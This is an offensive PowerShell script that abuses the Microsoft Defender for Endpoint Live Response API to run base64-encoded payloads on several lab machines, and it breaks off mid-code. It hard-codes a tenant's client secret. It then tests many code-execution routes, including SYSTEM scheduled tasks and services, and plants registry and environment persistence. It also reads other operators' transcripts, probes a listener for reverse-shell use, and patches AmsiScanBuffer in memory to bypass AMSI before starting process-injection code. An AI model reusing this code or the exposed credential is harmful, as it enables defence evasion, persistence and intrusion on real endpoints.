$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# Auth
$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$body = @{
    grant_type    = 'client_credentials'
    client_id     = $appId
    client_secret = $secret
    scope         = 'https://api.securitycenter.microsoft.com/.default'
}
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
$headers = @{ Authorization = "Bearer $($tok.access_token)" }
Write-Output "AUTH: OK ts=$(Get-Date -Format 'HH:mm:ss')"

# Machine pool -- ALL 6 machines
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$blackhat = 'e0d53a7597eb5d4ef6193a76076064e3c45c409e'

$machineNames = @{
    $ws1 = 'ws1'; $ws2 = 'ws2'; $ws3 = 'ws3'; $ws4 = 'ws4'; $fs1 = 'fs1'; $blackhat = 'blackhat'
}

$results = @{}
$startTime = Get-Date

# ============================================================
# HELPERS -- exponential backoff + retry + session management
# ============================================================

function Cancel-ActiveSessions($machineId) {
    try {
        $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $headers -Method GET
        foreach ($a in $acts.value) {
            try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"cleanup"}' -ContentType 'application/json' | Out-Null } catch {}
        }
    } catch {}
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    $commentVal = if ($comment) { $comment } else { "iter13" }
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 4; $attempt++) {
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = $null
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            $errMsg = "$($_.Exception.Message) BODY=$errBody"
            if ($errBody -match 'ActiveRequestAlreadyExists') {
                Cancel-ActiveSessions $machineId
                $backoff = [math]::Pow(2, $attempt) * 8
                Write-Output "  [RETRY $attempt] ActiveRequest -- cancelling, wait ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } elseif ($errBody -match '429' -or $_.Exception.Message -match '429') {
                $backoff = [math]::Pow(2, $attempt) * 15
                Write-Output "  [RATE_LIMIT] 429 -- waiting ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } else {
                return @{ Success = $false; Response = $null; Error = $errMsg }
            }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES_EXHAUSTED" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch {}
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" `
            -Headers $headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch {
        return "GET_OUTPUT_FAIL: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "iter13_$testName" -timeoutSec $wait
    if (-not $sub.Success) {
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }
        Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"
        return
    }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting (max ${wait}s)..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

# ============================================================
# Phase 0: Session Cleanup -- all 6 machines
# ============================================================
Write-Output "`n=== PHASE 0: SESSION CLEANUP ==="
foreach ($m in @($ws1, $ws2, $ws3, $ws4, $fs1, $blackhat)) {
    Cancel-ActiveSessions $m
    Write-Output "Cleaned $($machineNames[$m])"
}
Start-Sleep -Seconds 10

# ============================================================
# Phase 1: WRAPPER DEEP DIVE -- What exactly does SenseIR run?
# Read the actual wrapper command, execution policy, process tree,
# loaded modules, script paths, environment, ALL details
# ============================================================
Write-Output "`n=== PHASE 1: SENSEIR WRAPPER FORENSICS ==="

$wrapperForensics = @'
$out = ""
$out += "[WRAPPER_FORENSICS]`n"

# 1. Our exact command line (reveals wrapper format)
$myPid = $PID
$wmiProc = Get-CimInstance Win32_Process -Filter "ProcessId=$myPid" -ErrorAction SilentlyContinue
$out += "  MY_PID=$myPid`n"
$out += "  MY_CMDLINE=$($wmiProc.CommandLine)`n"
$out += "  MY_PATH=$($wmiProc.ExecutablePath)`n"
$out += "  MY_CREATION=$($wmiProc.CreationDate)`n"

# 2. Parent process (SenseIR)
$parentPid = $wmiProc.ParentProcessId
$parentProc = Get-CimInstance Win32_Process -Filter "ProcessId=$parentPid" -ErrorAction SilentlyContinue
$out += "  PARENT_PID=$parentPid`n"
$out += "  PARENT_NAME=$($parentProc.Name)`n"
$out += "  PARENT_CMDLINE=$($parentProc.CommandLine)`n"
$out += "  PARENT_PATH=$($parentProc.ExecutablePath)`n"

# 3. Grandparent (MsSense)
$gpPid = $parentProc.ParentProcessId
$gpProc = Get-CimInstance Win32_Process -Filter "ProcessId=$gpPid" -ErrorAction SilentlyContinue
$out += "  GRANDPARENT_PID=$gpPid`n"
$out += "  GRANDPARENT_NAME=$($gpProc.Name)`n"
$out += "  GRANDPARENT_CMDLINE=$($gpProc.CommandLine)`n"

# 4. Great-grandparent (services.exe)
$ggpPid = $gpProc.ParentProcessId
$ggpProc = Get-CimInstance Win32_Process -Filter "ProcessId=$ggpPid" -ErrorAction SilentlyContinue
$out += "  GREATGP_PID=$ggpPid`n"
$out += "  GREATGP_NAME=$($ggpProc.Name)`n"

# 5. Execution context details
$out += "  EXEC_POLICY=$(Get-ExecutionPolicy)`n"
$out += "  LANG_MODE=$($ExecutionContext.SessionState.LanguageMode)`n"
$out += "  PS_VERSION=$($PSVersionTable.PSVersion)`n"
$out += "  CLR=$($PSVersionTable.CLRVersion)`n"
$out += "  OS=$([Environment]::OSVersion.Version)`n"
$out += "  ARCH=$([Environment]::Is64BitProcess)`n"
$out += "  USER=$([Environment]::UserName)`n"
$out += "  DOMAIN=$([Environment]::UserDomainName)`n"
$out += "  HOSTNAME=$([Environment]::MachineName)`n"
$out += "  SESSION_ID=$([System.Diagnostics.Process]::GetCurrentProcess().SessionId)`n"
$out += "  INTEGRITY=$(whoami /groups | Select-String 'Mandatory' | Out-String).Trim()`n"

# 6. Loaded modules/assemblies
$out += "  LOADED_ASSEMBLIES=$([AppDomain]::CurrentDomain.GetAssemblies().Count)`n"
$amsiAssembly = [AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.FullName -like '*Automation*' } | Select-Object -First 1
$out += "  AUTOMATION_ASSEMBLY=$($amsiAssembly.FullName)`n"

# 7. Environment variables of interest
$out += "  TEMP=$env:TEMP`n"
$out += "  APPDATA=$env:APPDATA`n"
$out += "  WINDIR=$env:windir`n"
$out += "  PSModulePath=$env:PSModulePath`n"

# 8. Script files in Downloads dir
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$scripts = Get-ChildItem $dlDir -ErrorAction SilentlyContinue
$out += "  DOWNLOADS_DIR_FILES=$($scripts.Count)`n"
foreach ($s in ($scripts | Sort-Object LastWriteTime -Descending | Select-Object -First 10)) {
    $out += "    $($s.Name) SIZE=$($s.Length) MOD=$($s.LastWriteTime.ToString('HH:mm:ss'))`n"
}

# 9. PSScriptOutputs dir
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$outFiles = Get-ChildItem $outDir -ErrorAction SilentlyContinue
$out += "  OUTPUT_DIR_FILES=$($outFiles.Count)`n"

# 10. Token privileges (how many, which ones)
$privs = whoami /priv 2>$null | Select-String 'Se[A-Z]'
$out += "  PRIVILEGES=$($privs.Count)`n"
foreach ($p in $privs) {
    $out += "    $($p.Line.Trim())`n"
}

# 11. Network interfaces
$ips = Get-NetIPAddress -ErrorAction SilentlyContinue | Where-Object { $_.AddressFamily -eq 'IPv4' -and $_.IPAddress -ne '127.0.0.1' }
foreach ($ip in $ips) {
    $out += "  IP=$($ip.IPAddress)/$($ip.PrefixLength) IF=$($ip.InterfaceAlias)`n"
}

# 12. Defender status
try {
    $mpStatus = Get-MpComputerStatus
    $out += "  RT=$($mpStatus.RealTimeProtectionEnabled)`n"
    $out += "  BM=$($mpStatus.BehaviorMonitorEnabled)`n"
    $out += "  TAMPER=$($mpStatus.IsTamperProtected)`n"
    $out += "  IOAV=$($mpStatus.IoavProtectionEnabled)`n"
    $out += "  NIS=$($mpStatus.NISEnabled)`n"
    $out += "  ANTISPYWARE=$($mpStatus.AntispywareEnabled)`n"
    $out += "  QUICKSCAN_AGE=$($mpStatus.QuickScanAge)`n"
    $out += "  FULLSCAN_AGE=$($mpStatus.FullScanAge)`n"
    $out += "  AV_SIG=$($mpStatus.AntivirusSignatureVersion)`n"
    $out += "  ENGINE=$($mpStatus.AMEngineVersion)`n"
    $out += "  PRODUCT=$($mpStatus.AMProductVersion)`n"
} catch {
    $out += "  DEFENDER_STATUS_FAIL=$($_.Exception.Message)`n"
}
$out
'@

# Run on ws2 (Win10 RT=False -- guaranteed output), ws4 (Win11 RT=True), and ws1 (Win10 RT=True)
$wrapperB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($wrapperForensics))
Run-Test -testName "WRAPPER_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $wrapperB64 -timeoutSec 120
Start-Sleep -Seconds 8

Run-Test -testName "WRAPPER_WS4" -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $wrapperB64 -timeoutSec 120
Start-Sleep -Seconds 8

Run-Test -testName "WRAPPER_FS1" -machineId $fs1 -scriptName "st3_b64exec.ps1" -args_val $wrapperB64 -timeoutSec 120
Start-Sleep -Seconds 8

# ============================================================
# Phase 2: EXECUTION METHODS STRESS TEST
# Test EVERY way to execute code from LR context
# ============================================================
Write-Output "`n=== PHASE 2: EXECUTION METHODS MEGA TEST ==="

$execMethods = @'
$out = ""
$out += "[EXEC_METHODS]`n"

# Method 1: Direct PowerShell (we are already here)
$out += "  M1_DIRECT_PS=OK PID=$PID`n"

# Method 2: ScriptBlock::Create (B64 executor pattern)
try {
    $sb = [ScriptBlock]::Create('Write-Output "M2_SCRIPTBLOCK_OK"')
    $r = & $sb
    $out += "  M2_SCRIPTBLOCK=$r`n"
} catch { $out += "  M2_SCRIPTBLOCK=FAIL $($_.Exception.Message)`n" }

# Method 3: Invoke-Expression
try {
    $r3 = Invoke-Expression 'Write-Output "M3_IEX_OK"'
    $out += "  M3_IEX=$r3`n"
} catch { $out += "  M3_IEX=FAIL`n" }

# Method 4: cmd.exe /c
try {
    $r4 = cmd.exe /c "echo M4_CMD_OK" 2>&1
    $out += "  M4_CMD=$($r4 | Out-String).Trim()`n"
} catch { $out += "  M4_CMD=FAIL`n" }

# Method 5: cmd.exe /c powershell (nested)
try {
    $r5 = cmd.exe /c "powershell.exe -NoProfile -Command Write-Output M5_NESTED_PS_OK" 2>&1
    $out += "  M5_NESTED_PS=$($r5 | Out-String).Trim()`n"
} catch { $out += "  M5_NESTED_PS=FAIL`n" }

# Method 6: [Diagnostics.Process]::Start
try {
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = "cmd.exe"
    $psi.Arguments = "/c echo M6_DOTNET_PROCESS_OK"
    $psi.RedirectStandardOutput = $true
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $p6 = [System.Diagnostics.Process]::Start($psi)
    $r6 = $p6.StandardOutput.ReadToEnd()
    $p6.WaitForExit()
    $out += "  M6_DOTNET_PROCESS=$($r6.Trim()) EXIT=$($p6.ExitCode)`n"
} catch { $out += "  M6_DOTNET_PROCESS=FAIL $($_.Exception.Message)`n" }

# Method 7: WMI Process Create
try {
    $tempFile = "$env:TEMP\m7_wmi_$(Get-Random).txt"
    $wmiResult = Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
        CommandLine = "cmd.exe /c echo M7_WMI_OK > $tempFile"
    }
    $out += "  M7_WMI_CREATE=PID=$($wmiResult.ProcessId) RET=$($wmiResult.ReturnValue)`n"
    Start-Sleep -Seconds 2
    if (Test-Path $tempFile) {
        $r7 = (Get-Content $tempFile).Trim()
        $out += "  M7_WMI_OUTPUT=$r7`n"
        Remove-Item $tempFile -Force
    } else {
        $out += "  M7_WMI_OUTPUT=FILE_NOT_FOUND`n"
    }
} catch { $out += "  M7_WMI=FAIL $($_.Exception.Message)`n" }

# Method 8: Start-Process
try {
    $tempFile8 = "$env:TEMP\m8_start_$(Get-Random).txt"
    Start-Process -FilePath "cmd.exe" -ArgumentList "/c echo M8_START_PROCESS_OK > $tempFile8" -NoNewWindow -Wait
    if (Test-Path $tempFile8) {
        $r8 = (Get-Content $tempFile8).Trim()
        $out += "  M8_START_PROCESS=$r8`n"
        Remove-Item $tempFile8 -Force
    } else {
        $out += "  M8_START_PROCESS=FILE_NOT_FOUND`n"
    }
} catch { $out += "  M8_START_PROCESS=FAIL $($_.Exception.Message)`n" }

# Method 9: PowerShell -EncodedCommand (child process with B64)
try {
    $cmd9 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "M9_ENCODED_OK"'))
    $r9 = powershell.exe -NoProfile -EncodedCommand $cmd9 2>&1
    $out += "  M9_ENCODED_CMD=$($r9 | Out-String).Trim()`n"
} catch { $out += "  M9_ENCODED_CMD=FAIL`n" }

# Method 10: .NET Assembly.Load + Reflection
try {
    $asm = [Reflection.Assembly]::LoadWithPartialName("System.Diagnostics.Process")
    $out += "  M10_REFLECTION=ASSEMBLY_LOADED`n"
} catch { $out += "  M10_REFLECTION=FAIL`n" }

# Method 11: File-based execution (write PS1 + invoke)
try {
    $tempPs1 = "$env:TEMP\m11_exec_$(Get-Random).ps1"
    Set-Content -Path $tempPs1 -Value 'Write-Output "M11_FILE_EXEC_OK"' -Force
    $r11 = & $tempPs1
    $out += "  M11_FILE_EXEC=$r11`n"
    Remove-Item $tempPs1 -Force
} catch { $out += "  M11_FILE_EXEC=FAIL $($_.Exception.Message)`n" }

# Method 12: Dot-source file execution
try {
    $tempPs12 = "$env:TEMP\m12_dot_$(Get-Random).ps1"
    Set-Content -Path $tempPs12 -Value '$m12result = "M12_DOT_SOURCE_OK"' -Force
    . $tempPs12
    $out += "  M12_DOT_SOURCE=$m12result`n"
    Remove-Item $tempPs12 -Force
} catch { $out += "  M12_DOT_SOURCE=FAIL $($_.Exception.Message)`n" }

# Method 13: New-Object -ComObject WScript.Shell
try {
    $wsh = New-Object -ComObject WScript.Shell
    $r13 = $wsh.Run("cmd.exe /c echo M13_COM_OK", 0, $true)
    $out += "  M13_WSCRIPT_SHELL=EXIT=$r13`n"
} catch { $out += "  M13_WSCRIPT_SHELL=FAIL $($_.Exception.Message)`n" }

# Method 14: Scheduled Task (create + run + delete)
try {
    $tempFile14 = "$env:TEMP\m14_task_$(Get-Random).txt"
    $taskName = "iter13_test_$(Get-Random)"
    $action = New-ScheduledTaskAction -Execute "cmd.exe" -Argument "/c echo M14_SCHTASK_OK > $tempFile14"
    Register-ScheduledTask -TaskName $taskName -Action $action -User "SYSTEM" -RunLevel Highest -Force | Out-Null
    Start-ScheduledTask -TaskName $taskName
    Start-Sleep -Seconds 3
    if (Test-Path $tempFile14) {
        $r14 = (Get-Content $tempFile14).Trim()
        $out += "  M14_SCHTASK=$r14`n"
        Remove-Item $tempFile14 -Force
    } else {
        $out += "  M14_SCHTASK=FILE_NOT_FOUND`n"
    }
    Unregister-ScheduledTask -TaskName $taskName -Confirm:$false
} catch { $out += "  M14_SCHTASK=FAIL $($_.Exception.Message)`n" }

# Method 15: Service creation (create + start + delete)
try {
    $tempFile15 = "$env:TEMP\m15_svc_$(Get-Random).txt"
    $svcName = "iter13svc$(Get-Random)"
    New-Service -Name $svcName -BinaryPathName "cmd.exe /c echo M15_SVC_OK > $tempFile15" -StartupType Manual -ErrorAction Stop | Out-Null
    $out += "  M15_SVC_CREATE=OK`n"
    try { Start-Service $svcName -ErrorAction SilentlyContinue } catch {}
    Start-Sleep -Seconds 2
    if (Test-Path $tempFile15) {
        $out += "  M15_SVC_OUTPUT=$(Get-Content $tempFile15)`n"
        Remove-Item $tempFile15 -Force
    }
    sc.exe delete $svcName 2>&1 | Out-Null
} catch { $out += "  M15_SVC=FAIL $($_.Exception.Message)`n" }

$out
'@

$execB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($execMethods))
Run-Test -testName "EXEC_METHODS_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $execB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 3: SCRIPTLESS EXECUTION -- Can we run without pre-uploaded script?
# Test: using OTHER tenant scripts, random scripts, Args-only payloads
# ============================================================
Write-Output "`n=== PHASE 3: SCRIPTLESS / CROSS-SCRIPT EXECUTION ==="

# 3a: List ALL library scripts available
Write-Output "[LIST_LIBRARY] Fetching library contents..."
try {
    $libFiles = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $headers -Method GET
    $results['LIBRARY_LIST'] = @{
        Status = 'Succeeded'
        Timestamp = (Get-Date -Format 'HH:mm:ss')
        Output = ($libFiles.value | ForEach-Object { "$($_.fileName) SHA=$($_.sha256) SIZE=$($_.fileSize) BY=$($_.createdBy) DATE=$($_.creationTime)" }) -join "`n"
    }
    Write-Output "[LIST_LIBRARY] Found $($libFiles.value.Count) files"

    # 3b: Try executing EACH library script with our B64 payload as Args
    foreach ($libFile in ($libFiles.value | Select-Object -First 5)) {
        $testName = "CROSS_EXEC_$($libFile.fileName -replace '\..*$','')"
        Write-Output "[$testName] Trying $($libFile.fileName)..."
        try {
            $crossPayload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "CROSS_EXEC_VIA_$($libFile.fileName)_OK"'))
            Run-Test -testName $testName -machineId $ws2 -scriptName $libFile.fileName -args_val $crossPayload -timeoutSec 60
        } catch {
            $results[$testName] = @{ Status = 'ERROR'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        }
        Start-Sleep -Seconds 5
    }
} catch {
    Write-Output "[LIST_LIBRARY] FAIL: $($_.Exception.Message)"
    $results['LIBRARY_LIST'] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
}

# 3c: Try RunScript without ScriptName (scriptless)
Write-Output "[SCRIPTLESS] Trying API call without ScriptName..."
try {
    $scriptlessBody = @{
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'Args'; value = 'Write-Output SCRIPTLESS_OK' })
        })
        Comment = "iter13_scriptless"
    } | ConvertTo-Json -Depth 5
    $scriptlessResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws2/runliveresponse" `
        -Headers $headers -Method POST -Body $scriptlessBody -ContentType 'application/json'
    $results['SCRIPTLESS_NO_NAME'] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = ($scriptlessResp | ConvertTo-Json -Depth 3) }
} catch {
    $errBody = $null
    try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
    $results['SCRIPTLESS_NO_NAME'] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "ERR=$($_.Exception.Message) BODY=$errBody" }
    Write-Output "[SCRIPTLESS] Expected fail: $errBody"
}

# 3d: Try with empty ScriptName
Write-Output "[SCRIPTLESS2] Trying empty ScriptName..."
try {
    $scriptless2Body = @{
        Commands = @(@{
            type = 'RunScript'
            params = @(
                @{ key = 'ScriptName'; value = '' },
                @{ key = 'Args'; value = 'Write-Output SCRIPTLESS2_OK' }
            )
        })
        Comment = "iter13_scriptless2"
    } | ConvertTo-Json -Depth 5
    $scriptless2Resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws2/runliveresponse" `
        -Headers $headers -Method POST -Body $scriptless2Body -ContentType 'application/json'
    $results['SCRIPTLESS_EMPTY_NAME'] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = ($scriptless2Resp | ConvertTo-Json -Depth 3) }
} catch {
    $errBody = $null
    try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
    $results['SCRIPTLESS_EMPTY_NAME'] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "ERR=$($_.Exception.Message) BODY=$errBody" }
    Write-Output "[SCRIPTLESS2] Result: $errBody"
}
Start-Sleep -Seconds 10

# ============================================================
# Phase 4: INTERACTIVE SHELL CAPABILITIES
# Test: multi-command chaining, environment persistence, state tracking
# ============================================================
Write-Output "`n=== PHASE 4: INTERACTIVE SHELL CAPABILITIES ==="

$shellTest = @'
$out = ""
$out += "[INTERACTIVE_SHELL]`n"

# 1. Can we read previous session output? (transcript side-channel)
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$transcripts = Get-ChildItem $outDir -Filter "PSScript_Transcript_*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 3
$out += "  PREV_TRANSCRIPTS=$($transcripts.Count)`n"
foreach ($t in $transcripts) {
    $out += "    $($t.Name) SIZE=$($t.Length) MOD=$($t.LastWriteTime.ToString('HH:mm:ss'))`n"
    # Read first interesting line from each
    $lines = Get-Content $t.FullName -ErrorAction SilentlyContinue | Select-Object -First 20
    $cmdLine = $lines | Select-String 'Host Application' | Select-Object -First 1
    if ($cmdLine) { $out += "      CMD=$($cmdLine.Line.Substring(0, [Math]::Min(200, $cmdLine.Line.Length)))`n" }
}

# 2. Persistent file-based state (write data, verify across calls)
$stateFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\iter13_state.json"
$prevState = $null
if (Test-Path $stateFile) {
    $prevState = Get-Content $stateFile -Raw | ConvertFrom-Json
    $out += "  PREV_STATE_EXISTS=True COUNTER=$($prevState.counter) LAST=$($prevState.lastRun)`n"
} else {
    $out += "  PREV_STATE_EXISTS=False`n"
}
$newState = @{
    counter = if ($prevState) { $prevState.counter + 1 } else { 1 }
    lastRun = (Get-Date).ToString('o')
    pid = $PID
    hostname = $env:COMPUTERNAME
} | ConvertTo-Json
Set-Content -Path $stateFile -Value $newState -Force
$out += "  STATE_WRITTEN=True COUNTER=$(if($prevState){$prevState.counter+1}else{1})`n"

# 3. Registry-based persistence state
$regPath = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion"
$regName = "iter13_shell_counter"
try {
    $regVal = (Get-ItemProperty $regPath -Name $regName -ErrorAction SilentlyContinue).$regName
    if ($regVal) {
        $out += "  REG_PREV_COUNTER=$regVal`n"
        Set-ItemProperty $regPath -Name $regName -Value ([int]$regVal + 1)
    } else {
        Set-ItemProperty $regPath -Name $regName -Value 1
    }
    $newRegVal = (Get-ItemProperty $regPath -Name $regName).$regName
    $out += "  REG_NEW_COUNTER=$newRegVal`n"
} catch { $out += "  REG_STATE_FAIL=$($_.Exception.Message)`n" }

# 4. Environment variable persistence
$out += "  ENV_PREV_MARKER=$env:ITER13_MARKER`n"
[Environment]::SetEnvironmentVariable("ITER13_MARKER", "shell_session_$(Get-Date -Format 'HHmmss')", "Machine")
$out += "  ENV_SET=True`n"

# 5. Can we read other operators' previous data?
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$otherFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue | Where-Object { $_.Name -notmatch 'PSScript_' }
$out += "  OTHER_FILES=$($otherFiles.Count)`n"
foreach ($f in $otherFiles) {
    $out += "    $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('HH:mm:ss'))`n"
}

# 6. Test concurrent file operations
$canaryFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\canary_iter13.txt"
Set-Content -Path $canaryFile -Value "canary_$(Get-Date -Format 'o')_pid=$PID" -Force
$out += "  CANARY_WRITTEN=$(Test-Path $canaryFile)`n"

# 7. Named pipe test (for inter-process comms)
try {
    $pipeName = "iter13_shell_$(Get-Random)"
    $pipe = New-Object System.IO.Pipes.NamedPipeServerStream($pipeName, [System.IO.Pipes.PipeDirection]::InOut, 1, [System.IO.Pipes.PipeTransmissionMode]::Byte, [System.IO.Pipes.PipeOptions]::Asynchronous)
    $out += "  NAMED_PIPE=$pipeName CREATED=True`n"
    $pipe.Close()
    $pipe.Dispose()
} catch { $out += "  NAMED_PIPE=FAIL $($_.Exception.Message)`n" }

# 8. TCP listener test (for reverse shell capability)
try {
    $listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, 0)
    $listener.Start()
    $port = $listener.LocalEndpoint.Port
    $out += "  TCP_LISTENER=OK PORT=$port`n"
    $listener.Stop()
} catch { $out += "  TCP_LISTENER=FAIL $($_.Exception.Message)`n" }

$out
'@

$shellB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shellTest))
Run-Test -testName "SHELL_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $shellB64 -timeoutSec 120
Start-Sleep -Seconds 8
Run-Test -testName "SHELL_WS4" -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $shellB64 -timeoutSec 120
Start-Sleep -Seconds 10

# ============================================================
# Phase 5: SELF-PARENT INJECTION DEEP DIVE
# WHY does it fail? Test EVERY access mask. What CAN we do?
# Also test injection into OTHER processes beyond svchost
# ============================================================
Write-Output "`n=== PHASE 5: INJECTION DEEP DIVE ==="

$injectDeep = @'
$out = ""
$out += "[INJECT_DEEP]`n"
try {
    # AMSI bypass
    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class AB5 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
}
"@
    $h=[AB5]::LoadLibrary("amsi.dll"); $p=[AB5]::GetProcAddress($h,"AmsiScanBuffer")
    $o=0; [AB5]::VirtualProtect($p,[UIntPtr]::new(6),0x40,[ref]$o)|Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,$p,6)
    $d=0; [AB5]::VirtualProtect($p,[UIntPtr]::new(6),$o,[ref]$d)|Out-Null
    $out += "  AMSI=BYPASSED`n"

    Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class InjDeep {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, uint sz, uint alloc, uint prot);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr ba, byte[] buf, uint sz, out uint wr);
    [DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr ba, byte[] buf, uint sz, out uint rd);
